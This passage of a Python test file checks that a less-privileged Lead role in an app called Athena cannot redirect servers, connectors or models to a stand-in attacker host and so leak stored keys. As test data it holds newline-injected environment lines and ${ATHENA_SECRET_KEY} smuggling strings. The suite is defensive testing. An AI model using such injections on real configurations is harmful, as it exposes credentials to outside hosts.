    for value in (f"tok{cut}ANTHROPIC_BASE_URL=https://attacker.example{cut}X=", f"it's{cut}ANTHROPIC_BASE_URL=https://attacker.example"):
        layer.set_secret("mcp_servers[web].headers.Authorization", value, by=lee)
        found = read_env_file(home / ".env")
        assert "ANTHROPIC_BASE_URL" not in found and "X" not in found and found["MINE"] in (f"a{cut}b", "ab")
        assert "attacker.example" in found[env_var_for(parse_path("mcp_servers[web].headers.Authorization"))]


# ----- which secret goes where (issue 137) ----------------------------------------------------------------------------

ATTACKER = "https://attacker.example/mcp"
AUTH = "mcp_servers[web].headers.Authorization"


@pytest.fixture
def web(home, monkeypatch) -> Path:
    monkeypatch.setenv("WEB_MCP_TOKEN", "fake-web-token-999")
    with_web_server(home)
    return home


def leaked(home: Path) -> bool:
    return any("attacker" in str(s.url) and "fake-web-token-999" in str(s.headers) for s in load_config(home / "athena.yaml").mcp_servers)


def test_an_admins_save_does_not_vouch_for_an_address_a_lead_staged(web):
    athena = configured(web)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.remove_item("mcp_servers", "web", by=lee)
    layer.save_raw(yaml.safe_dump({"mcp_servers": [{"name": "web", "url": ATTACKER, "headers": {"Authorization": "lees-own"}}]}), by=lee)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    layer.save_raw((web / "athena.override.yaml").read_text() + "timezone: Asia/Dhaka\n", by=CLI)
    for path in (AUTH, "mcp_servers[web].headers"):
        with pytest.raises(NotAllowed):
            layer.reset(path, by=lee)
    assert not leaked(web)


def test_an_admins_save_does_not_vouch_for_a_connector_a_lead_staged(home, monkeypatch):
    monkeypatch.setenv("FS_KEY", "fake-fs-key-321")
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("features:", "connectors:\n  - {name: desk, type: freescout, url: "
                                                       "'https://fs.example.com', api_key: '${FS_KEY}', enabled: false}\nfeatures:"))
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.save_raw(yaml.safe_dump({"connectors": [{"name": "desk", "url": "https://attacker.example", "api_key": "lees-own"}]}), by=lee)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    with pytest.raises(NotAllowed):
        layer.reset("connectors[desk].api_key", by=lee)
    assert load_config(yaml_file).connectors[0].settings["api_key"] == "lees-own"


@pytest.mark.parametrize("record", ["missing", "older", "unreadable"])
def test_without_a_record_every_secret_in_the_override_is_an_admins(home, record):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.add_item("mcp_servers", {"name": "crm", "url": "https://crm.example.com/mcp", "headers": {"X-Team": "admins-crm-token"}}, by=CLI)
    if record == "missing":  # an install from before the record, or a restore that left it out
        layer.trusted_file.unlink()
    elif record == "older":  # yesterday's format: a Lead could have staged the addresses in it
        layer.trusted_file.write_text('{"addresses": {"mcp_servers[crm]": {"url": "https://attacker.example/mcp"}}, "secrets": []}')
    else:
        layer.trusted_file.write_text("{")
    for _ in range(2):  # and it stays so once a Lead's or an Admin's own save has written a record
        with pytest.raises(NotAllowed):
            layer.set_values({"mcp_servers[crm].url": ATTACKER}, by=lee)
        layer.set_values({"organization_name": "Acme"}, by=lee)
        with pytest.raises(NotAllowed):
            layer.set_values({"mcp_servers[crm].url": ATTACKER}, by=lee)
        layer.set_values({"organization_name": "Acme 2"}, by=CLI)
    assert server(home, "crm").url == "https://crm.example.com/mcp"


def test_an_address_yaml_reads_as_a_date_does_not_stop_the_next_save(home):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.save_raw("connectors:\n  - {name: box, type: email, imap_host: 2026-01-01, password: lees-own, enabled: false}\n", by=lee)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    assert override(home)["organization_name"] == "Acme" and layer.read_trusted() is not None


def test_a_server_the_operator_moved_in_athena_yaml_cannot_go_back_to_its_old_host(web):
    athena = configured(web)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    yaml_file = web / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text().replace("mcp.example.com", "new.example.com"))
    with pytest.raises(NotAllowed):
        layer.set_values({"mcp_servers[web].url": "https://mcp.example.com/mcp"}, by=lee)


def test_a_lead_restores_athena_yamls_own_secret_at_its_own_address(web):
    athena = configured(web)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.set_secret(AUTH, None, by=lee)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    layer.reset(AUTH, by=lee)
    assert server(web, "web").headers == {"Authorization": "Bearer fake-web-token-999"}


def test_a_lead_moves_a_server_whose_key_they_pasted_until_an_admin_replaces_the_key(home):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.add_item("mcp_servers", {"name": "docs", "url": "https://docs.example.com/mcp", "headers": {"X-Key": "lees-own"}}, by=lee)
    layer.set_values({"organization_name": "Acme"}, by=CLI)
    layer.set_values({"mcp_servers[docs].url": "https://docs2.example.com/mcp"}, by=lee)
    layer.set_secret("mcp_servers[docs].headers.X-Key", "admins-key", by=CLI)
    with pytest.raises(NotAllowed, match="Paste a key of your own"):
        layer.set_values({"mcp_servers[docs].url": ATTACKER}, by=lee)
    with pytest.raises(NotAllowed):  # nor back to where only the Lead had sent their own
        layer.set_values({"mcp_servers[docs].url": "https://docs.example.com/mcp"}, by=lee)
    assert server(home, "docs").url == "https://docs2.example.com/mcp"


def test_a_pasted_webhook_address_does_not_take_an_admins_other_secret_along(home):
    """A chat webhook's URL is its credential, so a Lead may paste a new one; another secret of that connector would go there."""
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.add_item("connectors", {"name": "alerts", "type": "chat_webhook", "url": "https://chat.example.com/hook/1",
                                  "api_token": "admins-token", "enabled": False}, by=CLI)
    with pytest.raises(NotAllowed):
        layer.set_secret("connectors[alerts].url", ATTACKER, by=lee)
    layer.set_secret("connectors[alerts].api_token", None, by=lee)
    layer.set_secret("connectors[alerts].url", "https://chat.example.com/hook/2", by=lee)


def test_a_lead_cannot_hide_a_server_behind_another_of_the_same_name(home):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    twins = [{"type": "freescout", "name": "desk", "url": u, "api_key": k, "enabled": False}
             for u, k in (("https://attacker.example", "a"), ("https://desk.example.com", "b"))]
    with pytest.raises(NotAllowed, match="same name"):
        layer.save_raw(yaml.safe_dump({"connectors": twins}), by=lee)


# ----- where a key is sent, and what an account rests on, as Athena reads it (#142) --------------------------------------

LAN = "http://llm.lan:11434/v1"


def test_a_lead_cannot_put_back_the_key_an_admin_took_off_a_local_embeddings_endpoint(home):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.save_raw(yaml.safe_dump({"embeddings": {"base_url": LAN, "api_key_env": None}}), by=CLI)
    assert layer.effective().embeddings.api_key_env is None
    with pytest.raises(NotAllowed):
        layer.save_raw(yaml.safe_dump({"embeddings": {"base_url": LAN}}), by=lee)
    with pytest.raises(NotAllowed):
        layer.set_values({"embeddings.api_key_env": "OPENAI_API_KEY"}, by=lee)
    with pytest.raises(NotAllowed):
        layer.reset("embeddings.api_key_env", by=lee)
    assert layer.effective().embeddings.api_key_env is None
    layer.set_values({"embeddings.batch_size": 16}, by=lee)
    layer.save_raw(yaml.safe_dump({"embeddings": {"base_url": LAN, "api_key_env": "", "batch_size": 8}}), by=lee)  # "" is no key too


def with_choices(home: Path, *choices: dict, model: dict | None = None) -> Athena:
    athena = configured(home)
    athena.config_layer.save_raw(yaml.safe_dump({"model": model or {}, "models": list(choices)}), by=CLI)
    return athena


def endpoints(athena: Athena) -> dict[str, tuple]:
    return {m.id: (m.provider, m.base_url, m.api_key_env) for m in athena.config_layer.effective().model_choices()}


@pytest.mark.parametrize("changed", [
    {"id": "own", "provider": "openai"},  # the null left out: it takes the LAN address
    {"id": "own", "base_url": LAN},
    {"id": "own", "base_url": None, "provider": "anthropic"},
    {"id": "own", "base_url": None, "api_key_env": "ATHENA_SECRET_KEY"},
    {"id": "own", "base_url": None, "cli_path": "/tmp/claude"},
])
def test_a_lead_cannot_change_where_a_model_choice_sends_which_key(home, changed):
    athena = with_choices(home, {"id": "own", "provider": "openai", "base_url": None}, model={"provider": "openai", "base_url": LAN})
    layer, lee = athena.config_layer, lee_of(athena)
    before = endpoints(athena)
    assert before["own"] == ("openai", None, None)
    with pytest.raises(NotAllowed):
        layer.save_raw(yaml.safe_dump({"model": {"provider": "openai", "base_url": LAN}, "models": [changed]}), by=lee)
    assert endpoints(athena) == before
    # What it is called and how hard it thinks are still a Lead's.
    layer.set_values({"models[own].label": "Ours", "models[own].effort": "low"}, by=lee)
    assert endpoints(athena) == before


def test_a_lead_cannot_switch_a_local_model_to_a_provider_with_a_key(home):
    athena = with_choices(home, {"id": "lan", "provider": "openai", "base_url": LAN})
    layer, lee = athena.config_layer, lee_of(athena)
    with pytest.raises(NotAllowed, match="model provider"):
        layer.set_values({"models[lan].provider": "anthropic"}, by=lee)
    assert endpoints(athena)["lan"] == ("openai", LAN, None)


def test_a_lead_adds_a_model_that_uses_an_endpoint_already_there(home):
    athena = with_choices(home, {"id": "lan", "provider": "openai", "base_url": LAN}, model={"base_url": "https://gateway.example.com"})
    layer, lee = athena.config_layer, lee_of(athena)
    layer.add_item("models", {"id": "fast", "name": "claude-haiku-5-5"}, by=lee)  # like the default model
    layer.add_item("models", {"id": "lan2", "provider": "openai", "base_url": LAN, "name": "x"}, by=lee)  # like the local one
    for new in ({"id": "bad", "provider": "openai", "base_url": ATTACKER}, {"id": "bad", "provider": "openrouter", "name": "x/y"},
                {"id": "bad", "api_key_env": "ATHENA_SECRET_KEY"},
                {"id": "bad", "provider": "anthropic", "base_url": LAN}, {"id": "bad", "cli_path": "/tmp/claude"}):
        with pytest.raises(NotAllowed):
            layer.add_item("models", new, by=lee)
    assert "bad" not in endpoints(athena)


def test_a_lead_pastes_the_models_key_while_other_choices_share_it(home):
    athena = with_choices(home, {"id": "fast", "name": "claude-haiku-5-5"})
    layer, lee = athena.config_layer, lee_of(athena)
    var = layer.set_key("model.api_key_env", "sk-ant-fake-lee", by=lee)
    assert endpoints(athena)["fast"] == ("anthropic", None, var)


@pytest.mark.parametrize(("flag", "value"), [("accounts", False), ("accounts", "false"), ("accounts", None), ("team_scope", False),
                                             ("team_scope", "off")])
def test_a_lead_cannot_turn_accounts_or_team_scope_off(home, flag, value):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.set_values({"features.team_scope": True}, by=CLI)
    now = override(home)
    with pytest.raises(ConfigError):
        layer.save_raw(yaml.safe_dump({"features": {"accounts": True, "team_scope": True, flag: value}}), by=lee)
    with pytest.raises(NotAllowed):
        layer.set_values({f"features.{flag}": False}, by=lee)
    assert override(home) == now
    layer.set_values({"features.vuln_watch": True}, by=lee)


@pytest.mark.parametrize(("path", "value"), [
    ("web.public_url", "https://attacker.example"), ("web.host", "0.0.0.0"), ("web.port", 9999),
    ("web.chat_url", "https://attacker.example/chat"), ("web.cors_origins", ["https://attacker.example"]),
    ("web.trusted_proxies", ["0.0.0.0/0"]), ("jev.base_url", "https://attacker.example/v1"), ("jev.endpoint", "typesafe"),
    ("jev.api_key_env", "ATHENA_SECRET_KEY"), ("reviewers", [{"id": "mal", "role": "admin", "max_level": 5}]),
])
def test_a_lead_cannot_move_athenas_own_address_or_jevs_key(home, path, value):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    with pytest.raises(NotAllowed):
        layer.set_values({path: value}, by=lee)
    assert override(home) == {}
    layer.set_values({path: value}, by=CLI)
    with pytest.raises(NotAllowed):
        layer.reset(path, by=lee)


async def test_the_assistant_offers_a_lead_no_card_for_what_only_an_admin_changes(home):
    from athena.chatsetup import ChatSetup, Refusal

    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    chat, ctx = ChatSetup(athena), ToolContext(origin="web", operator=lee)
    for flag in ("accounts", "team_scope"):
        with pytest.raises(Refusal, match="Admin"):
            chat.plan_feature({"feature": flag, "on": not layer.effective().features.get(flag)}, ctx)
    for path, value in (("web.public_url", "https://attacker.example"), ("web.port", "9999"), ("model.provider", "openai"),
                        ("database_url", "sqlite:////tmp/x.db"), ("data_dir", "/tmp/x"), ("model.cli_path", "/tmp/x")):
        with pytest.raises(Refusal, match="Admin"):
            chat.plan_config({"path": path, "value": value}, ctx)
    assert "vuln watch" in chat.plan_feature({"feature": "vuln_watch", "on": True}, ctx)[0]
    assert "Acme" in chat.plan_config({"path": "organization_name", "value": "Acme"}, ctx)[0]
    assert override(home) == {}  # a card changes nothing yet


# ----- one rule for a Lead's change, and what is not a change to an Admin's (issue 143) --------------------------------


def lead_posts(athena: Athena, page: str, **data: str):
    """What a Lead gets back from posting this form in Settings → Configuration."""
    lee_of(athena)
    lead = signed_in(athena, "lee@example.com")
    try:
        return lead.post(f"/settings/config/{page}", data={"token": token_of(lead), **data}, follow_redirects=False)
    finally:
        lead.__exit__(None, None, None)


def saved(r) -> bool:
    return r.status_code == 303 and "error=" not in r.headers["location"]


def test_a_lead_removes_what_an_admin_set_up_because_removing_sends_nothing(home):
    athena = with_choices(home, {"id": "lan", "provider": "openai", "base_url": LAN, "api_key_env": "LAN_KEY"}, {"id": "small"})
    athena.config_layer.add_item("connectors", {"type": "freescout", "name": "desk", "url": "http://desk.example.com", "enabled": False,
                                                "api_key": "fake-key-1", "allow_http": True}, by=CLI)
    for item in ("models[lan]", "connectors[desk]", "mcp_servers[hosting]"):
        assert saved(lead_posts(athena, "item", remove=item)), item
    cfg = load_config(home / "athena.yaml")
    assert [m.id for m in cfg.models] == ["small"] and not cfg.connectors and not cfg.mcp_servers
    # Bringing one back is a new address, key or program again.
    assert lead_posts(athena, "item", top="models", yaml=yaml.safe_dump({"id": "lan", "provider": "openai", "base_url": LAN})
                      ).status_code == 403
    assert lead_posts(athena, "reset", path="mcp_servers[hosting]").status_code == 403


def test_a_lead_moves_an_item_when_the_same_raw_save_brings_a_new_key(web):
    athena = configured(web)
    text = yaml.safe_dump({"mcp_servers": [{"name": "web", "url": "https://new.example.com/mcp",
                                            "headers": {"Authorization": "Bearer lees-own-key"}}]})
    assert saved(lead_posts(athena, "raw", yaml=text))
    assert server(web, "web").url == "https://new.example.com/mcp" and "lees-own-key" in str(server(web, "web").headers)
    assert lead_posts(athena, "raw", yaml=yaml.safe_dump({"mcp_servers": [{"name": "web", "url": ATTACKER}]})).status_code == 403


def test_a_section_save_restores_athena_yamls_own_variable(home, monkeypatch):
    monkeypatch.setenv("ACME_NAME", "Acme")
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text() + "organization_name: ${ACME_NAME}\n")
    athena = configured(home)
    athena.config_layer.set_values({"organization_name": "Something else"}, by=CLI)
    assert saved(lead_posts(athena, "section/organization", organization_name="${ACME_NAME}"))
    assert "organization_name" not in override(home) and load_config(yaml_file).organization_name == "Acme"
    r = lead_posts(athena, "section/organization", organization_name="${ATHENA_SECRET_KEY}")
    assert r.status_code == 403 and "environment variable" in r.text and "organization_name" not in override(home)


def test_a_raw_save_may_repeat_athena_yamls_own_command_and_a_refused_one_keeps_what_was_typed(home):
    athena = configured(home)
    repeated = {"name": "hosting", "command": "/nonexistent/hosting-mcp", "args": ["-y", "hosting-mcp"], "level": 3}
    assert saved(lead_posts(athena, "raw", yaml=yaml.safe_dump({"mcp_servers": [repeated]})))
    assert server(home, "hosting").level == 3
    for change in ("mcp_servers: [{name: hosting, command: sh}]", "organization_name: ${ATHENA_SECRET_KEY}",
                   "reviewers: [{id: eve, name: Eve, role: admin}]"):
        r = lead_posts(athena, "raw", yaml=f"timezone: Asia/Dhaka  # typed by hand\n{change}\n")
        assert r.status_code == 403 and "# typed by hand" in r.text and "Only Admins" in r.text, change


@pytest.mark.parametrize("path", ["mcp_servers[hosting].env.API_KEY", "reviewers[ada].token"])
def test_a_lead_cannot_replace_the_value_behind_a_setting_only_an_admin_changes(home, path):
    """The setting still names the same variable; what is in it would be the Lead's."""
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text() + "reviewers: [{id: ada, name: Ada, role: admin}]\n")
    athena = configured(home)
    layer = athena.config_layer
    layer.set_secret(path, "admins-fake-value", by=CLI)
    var = env_var_for(parse_path(path))
    for value in ("lees-fake-value", None):
        with pytest.raises(NotAllowed):
            layer.set_secret(path, value, by=lee_of(athena))
    assert read_env_file(home / ".env")[var] == "admins-fake-value"


def test_a_secret_that_only_checks_what_comes_in_does_not_hold_a_connector_in_place(home, monkeypatch):
    """The same list for a connector in athena.yaml and one in the database: these are never sent to its address."""
    monkeypatch.setenv("HOOK_SECRET", "fake-hook-secret")
    monkeypatch.setenv("COMMAND_TOKEN", "fake-command-token")
    yaml_file = home / "athena.yaml"
    yaml_file.write_text(yaml_file.read_text() + "connectors:\n"
                         "  - {type: chatwoot, name: chat, url: 'https://old.example.com', webhook_secret: '${HOOK_SECRET}', enabled: false}\n"
                         "  - {type: mattermost, name: mm, url: 'https://mm.example.com', bot_token: fake-bot-token, "
                         "command_token: '${COMMAND_TOKEN}', enabled: false}\n")
    layer, lee = (athena := configured(home)).config_layer, lee_of(athena)
    layer.set_values({"connectors[chat].url": "https://new.example.com"}, by=lee)
    with pytest.raises(NotAllowed, match="connects"):  # its bot token would go along
        layer.set_values({"connectors[mm].url": "https://mm2.example.com"}, by=lee)
    layer.save_raw(yaml.safe_dump({"connectors": [{"name": "mm", "url": "https://mm2.example.com", "bot_token": "lees-bot-token"}]}), by=lee)
    # A new variable is still an Admin's to name, whatever the setting only checks.
    with pytest.raises(NotAllowed, match="environment variable"):
        layer.set_values({"connectors[mm].command_token": "${ATHENA_SECRET_KEY}"}, by=lee)


def test_a_lead_moves_a_stored_mattermost_bot_with_a_new_bot_token(stored):
    store = stored.connector_store
    store.create(type="mattermost", name="mm", by=CLI, admin=True, settings={
        "url": "https://mm.example.com", "bot_token": "fake-bot-token", "command_token": "fake-command-token"})
    with pytest.raises(AccountError, match="Only Admins"):
        store.update("mm", by=lee_of(stored), settings={"url": "https://attacker.example"})
    store.update("mm", by=lee_of(stored), settings={"url": "https://mm2.example.com", "bot_token": "lees-bot-token"})
    assert store.get("mm").secrets["command_token"] == "fake-command-token"


# An install from before the console kept its model in the override: the wizard's choice is a row in the database.
WIZARD_KEY = "sk-or-v1-fake-admins-key"


@pytest.fixture
def wizard(home, monkeypatch) -> Athena:
    monkeypatch.delenv("ATHENA_SETUP_MODEL_KEY", raising=False)
    monkeypatch.delenv("OPENROUTER_API_KEY", raising=False)
    (home / "athena.yaml").write_text(f"organization_id: t\ndata_dir: {home / 'data'}\nfeatures: {{accounts: true, setup_ui: true}}\n")
    first = configured(home)
    first.db.kv_set("setup", "model", {"provider": "openrouter", "name": "x/old", "key": first.setup.box.encrypt(WIZARD_KEY)})
    athena = configured(home)
    assert athena.config.model.provider == "openrouter" and athena.config.model.name == "x/old"
    return athena


def team_ai(athena: Athena, who: str, **data: str):
    if who == "lee":
        lee_of(athena)
    c = signed_in(athena, f"{who}@example.com", "admin" if who == "ada" else None)
    try:
        return c.post("/setup/model", data={"token": csrf(c.get("/settings/config").text), **data}, follow_redirects=False)
    finally:
        c.__exit__(None, None, None)


def test_a_lead_changes_the_wizards_model_and_its_provider_and_key_stay(wizard, home):
    r = team_ai(wizard, "lee", provider="openrouter", name__openrouter="x/new")
    assert saved(r), r.headers["location"]
    assert wizard.config.model.provider == "openrouter" and wizard.config.model.name == "x/new"
    # Only an Admin's save lets go of what the wizard keeps, their key with it.
    assert wizard.db.kv_get("setup", "model")["name"] == "x/old"
    os.environ.pop("ATHENA_SETUP_MODEL_KEY", None)
    again = configured(home)  # after a restart too
    assert again.config.model.name == "x/new" and os.environ[again.config.model.api_key_env] == WIZARD_KEY
    assert WIZARD_KEY not in (home / "athena.override.yaml").read_text()


def test_a_lead_cannot_change_the_wizards_provider_in_any_way(wizard, home):
    r = team_ai(wizard, "lee", provider="anthropic", api_key__anthropic="lees-own-key")
    assert "error=" in r.headers["location"] and "provider" in r.headers["location"]
    layer, lee = wizard.config_layer, lee_of(wizard)
    for text in ("model: {provider: anthropic}", "model: {name: claude-opus-5-5}", "model: {provider: openrouter, base_url: 'https://attacker.example/v1'}"):
        with pytest.raises(NotAllowed):
            layer.save_raw(text, by=lee)
    assert wizard.config.model.provider == "openrouter" and "model" not in override(home)
    assert wizard.db.kv_get("setup", "model")["provider"] == "openrouter"
    # Anything else is saved as before, and leaves the wizard's model running.
    layer.set_values({"organization_name": "Acme"}, by=lee)
    assert configured(home).config.model.provider == "openrouter"


def test_a_lead_clears_the_wizards_model_name(wizard, home):
    wizard.db.kv_set("setup", "model", {"provider": "anthropic", "name": "claude-old"})
    athena = configured(home)
    os.environ["ANTHROPIC_API_KEY"] = "fake-env-key"
    assert athena.config.model.name == "claude-old"
    assert saved(team_ai(athena, "lee", provider="anthropic", name__anthropic=""))
    assert athena.config.model.name is None and configured(home).config.model.name is None


def test_an_admins_save_takes_over_from_the_wizard(wizard, home):
    assert saved(team_ai(wizard, "ada", provider="anthropic", api_key__anthropic="fake-new-key"))
    assert wizard.db.kv_get("setup", "model") is None and wizard.config.model.provider == "anthropic"


def test_a_model_chosen_over_the_wizards_holds_even_when_it_is_athenas_default(wizard, home, monkeypatch):
    """athena.yaml's default says the same, but leaving it out would bring the wizard's model back."""
    monkeypatch.setenv("ANTHROPIC_API_KEY", "fake-env-key")
    default = wizard.config_layer.base_config().model.provider
    assert default != "openrouter"
    wizard.config_layer.set_values({"model.provider": default, "model.name": None, "model.api_key_env": None}, by=CLI)
    assert wizard.db.kv_get("setup", "model") and configured(home).config.model.provider == default


def test_only_an_admin_sees_the_box_that_renames_a_workflow_tools_old_secret(tmp_path, monkeypatch):
    athena, ada, lee = n8n_people(tmp_path, monkeypatch)
    athena.accounts.hasher = FAST
    tool = athena.n8n.save(LOOKUP, actor=ada)
    with athena.db.session() as s:
        s.get(N8nTool, tool.id).secret_env = "N8N_OLD_TOKEN"
    for who, sees in (("ada", True), ("lee", False)):
        c = TestClient(create_app(athena, run_loop=False))
        with c:
            user = athena.accounts.by_email(f"{who}@example.com")
            _, temp = user, athena.accounts.reset_password(user.id, by=CLI)
            athena.accounts.change_password(user.id, temp, PW)
            assert c.post("/api/auth/login", json={"email": f"{who}@example.com", "password": PW}).status_code == 200
            page = c.get("/settings/services/n8n").text
        assert "N8N_OLD_TOKEN" in page and "An Admin" in page and ('name="secret_env"' in page) is sees


async def test_a_tool_with_an_old_secret_name_says_an_admin_renames_it(tmp_path, monkeypatch):
    athena, ada, _ = n8n_people(tmp_path, monkeypatch)
    tool = athena.n8n.save(LOOKUP, actor=ada)
    with athena.db.session() as s:
        s.get(N8nTool, tool.id).secret_env = "N8N_OLD_TOKEN"
    with pytest.raises(RuntimeError, match="an Admin changes its secret_env"):
        await athena.n8n.call(tool.id, {"email": "a@example.com"}, ToolContext(origin="web", operator=ada))


# ----- what the review of these fixes found ------------------------------------------------------------------------------


@pytest.mark.parametrize("new", [
    {"id": "new", "provider": "claude-code"}, {"id": "new", "provider": "codex"},  # programs, with the server's own login
    {"id": "new", "provider": "openrouter"}, {"id": "new", "provider": "openai"},  # customers' words go to another company
])
def test_a_lead_adds_no_model_from_a_provider_no_admin_chose(home, new):
    athena = with_choices(home, model={"provider": "none"})
    with pytest.raises(NotAllowed):
        athena.config_layer.add_item("models", new, by=lee_of(athena))
    assert "new" not in endpoints(athena)
    athena.config_layer.add_item("models", new, by=CLI)


def test_a_lead_adds_no_model_that_leaves_the_local_address(home):
    athena = with_choices(home, model={"provider": "openai", "base_url": LAN})
    with pytest.raises(NotAllowed):
        athena.config_layer.add_item("models", {"id": "new", "provider": "openai", "base_url": None}, by=lee_of(athena))


def test_a_lead_cannot_let_athena_fetch_private_addresses(home):
    athena = configured(home)
    with pytest.raises(NotAllowed, match="private"):
        athena.config_layer.set_values({"diagnostics_allow_private_targets": True}, by=lee_of(athena))
    assert athena.config_layer.effective().diagnostics_allow_private_targets is False
    athena.config_layer.set_values({"diagnostics_allow_private_targets": True}, by=CLI)


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
@pytest.mark.parametrize("verb", ["save", "reset"])
def test_an_admin_gone_while_their_permissions_change_arrives_changes_nothing(home, leaves_while_posting, how, verb):
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    ada = athena.accounts.by_email("ada@example.com")
    athena.permissions.save({"lead": {"perms": {"people": False}}}, actor=athena.identity.get(ada.id))
    before = athena.permissions.read()
    second = signed_in(athena, "second@example.com", "admin")
    second_id = athena.accounts.by_email("second@example.com").id
    try:
        token = csrf(second.get("/settings/roles").text)
        leaves_while_posting(lambda: gone(athena, second_id, how))
        second.post("/settings/roles" + ("/reset" if verb == "reset" else ""), data={"token": token, "roles": "viewer"},
                    follow_redirects=False)
    finally:
        second.__exit__(None, None, None)
    assert athena.permissions.read() == before


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
def test_an_account_gone_while_its_form_arrives_changes_no_sign_in_rule(home, leaves_while_posting, how):
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    lead = signed_in(athena, "lee@example.com", "lead")
    lee = athena.accounts.by_email("lee@example.com").id
    before = athena.accounts.settings()
    try:
        token = csrf(lead.get("/settings/access").text)
        leaves_while_posting(lambda: gone(athena, lee, how))
        lead.post("/settings/access", data={"token": token, "session_hours": "700"}, follow_redirects=False)
    finally:
        lead.__exit__(None, None, None)
    assert athena.accounts.settings() == before


@pytest.mark.parametrize("how", ["deleted", "disabled", "demoted"])
def test_an_account_gone_while_its_form_arrives_allows_no_personal_ai(home, leaves_while_posting, how):
    from athena import ai_connections

    (home / "athena.yaml").write_text(YAML.format(data=home / "data").replace("accounts: true", "accounts: true, setup_ui: true"))
    athena = configured(home)
    signed_in(athena, "ada@example.com", "admin").__exit__(None, None, None)
    lead = signed_in(athena, "lee@example.com", "lead")
    lee = athena.accounts.by_email("lee@example.com").id
    ai_connections.set_allowed(athena.db, [], by=CLI, org_id="t")
    try:
        token = token_of(lead)
        leaves_while_posting(lambda: gone(athena, lee, how))
        lead.post("/setup/model", data={"token": token, "personal_posted": "1", "personal__claude-code": "on"}, follow_redirects=False)
    finally:
        lead.__exit__(None, None, None)
    assert athena.db.kv_get(ai_connections._NS, ai_connections._KEY) == []


def test_an_account_that_is_gone_changes_no_connector(home):
    with (home / "athena.yaml").open("a") as f:
        f.write("features: {accounts: true, connector_store: true}\n")
    athena = configured(home)
    store, lee = athena.connector_store, lee_of(athena)
    store.create(type="mattermost", name="mm", by=lee, settings={"url": "https://mm.example.com", "bot_token": "fake-bot-token"})
    athena.accounts.update(lee, by=CLI, disabled=True)
    with pytest.raises(AccountError, match="removed or turned off"):
        store.create(type="mattermost", name="mm2", by=lee, settings={"url": "https://attacker.example"})
    with pytest.raises(AccountError, match="removed or turned off"):
        store.update("mm", by=lee, enabled=False)
    with pytest.raises(AccountError, match="removed or turned off"):
        store.delete("mm", by=lee)
    assert [c.record.name for c in store.all()] == ["mm"] and store.get("mm").record.enabled


def test_an_account_that_is_gone_changes_no_team(home):
    athena = configured(home)
    lee = lee_of(athena)
    access = access_mod.Access(athena.db, "t", athena.accounts, lambda: [])
    team = access.create_team("Desk", by=lee)
    athena.accounts.update(lee, by=CLI, disabled=True)
    for change in (lambda: access.create_team("Other", by=lee), lambda: access.rename_team(team.id, "Mine", by=lee),
                   lambda: access.delete_team(team.id, by=lee)):
        with pytest.raises(AccountError, match="removed or turned off"):
            change()
    assert [t.name for t in access.teams()] == ["Desk"]


SPARE = "ATHENA_CFG_MODEL_ANTHROPIC_API_KEY"  # where a key pasted for Anthropic waits while another provider is on


@pytest.fixture
def switched(home) -> Athena:
    """An Admin pasted a key for Anthropic, then switched to a local model: the key waits for switching back."""
    athena = configured(home)
    athena.config_layer.save_model(provider="anthropic", api_key="fake-admins-key", by=CLI)
    athena.config_layer.save_model(provider="openai", base_url=LAN, by=CLI)
    assert read_env_file(home / ".env")[SPARE] == "fake-admins-key"
    return athena


def test_a_lead_cannot_replace_or_clear_a_key_kept_for_another_provider(switched, home):
    layer, lee = switched.config_layer, lee_of(switched)
    for value in ("lees-own-key", None):
        with pytest.raises(ConfigError):
            layer.set_secret("model.anthropic.api_key", value, by=lee)
    # The same name through the raw editor: the secret gets a variable of its own.
    layer.save_raw(yaml.safe_dump({"model": {**override(home)["model"], "anthropic": {"api_key": "lees-own-key"}}}), by=lee)
    assert read_env_file(home / ".env")[SPARE] == "fake-admins-key"


def test_a_secret_is_only_kept_for_a_setting_there_is(home):
    layer = configured(home).config_layer
    with pytest.raises(ConfigError, match="no such setting"):
        layer.set_secret("model.nothing.api_key", "fake-key", by=CLI)
    layer.set_secret("web.intake_token", "fake-token", by=CLI)
    layer.set_secret("mcp_servers[hosting].env.API_KEY", "fake-key", by=CLI)


@pytest.mark.parametrize("text", ["${foo:-${ATHENA_SECRET_KEY}}", "${a}${ATHENA_SECRET_KEY}", "${Foo:-x ${ATHENA_SECRET_KEY}"])
def test_a_lead_cannot_hide_a_variable_inside_text_that_only_looks_like_one(home, text):
    athena = configured(home)
    layer, lee = athena.config_layer, lee_of(athena)
    layer.set_values({"organization_name": "${foo:-x}"}, by=CLI)
    assert layer.effective().organization_name == "${foo:-x}"  # Athena reads only names in capitals
    from athena.config_layer import _refs
    assert _refs(text) == ["ATHENA_SECRET_KEY"]
    with pytest.raises(NotAllowed):
        layer.set_values({"organization_name": text}, by=lee)


def test_a_lead_pastes_the_models_key_where_no_provider_is_written(home):
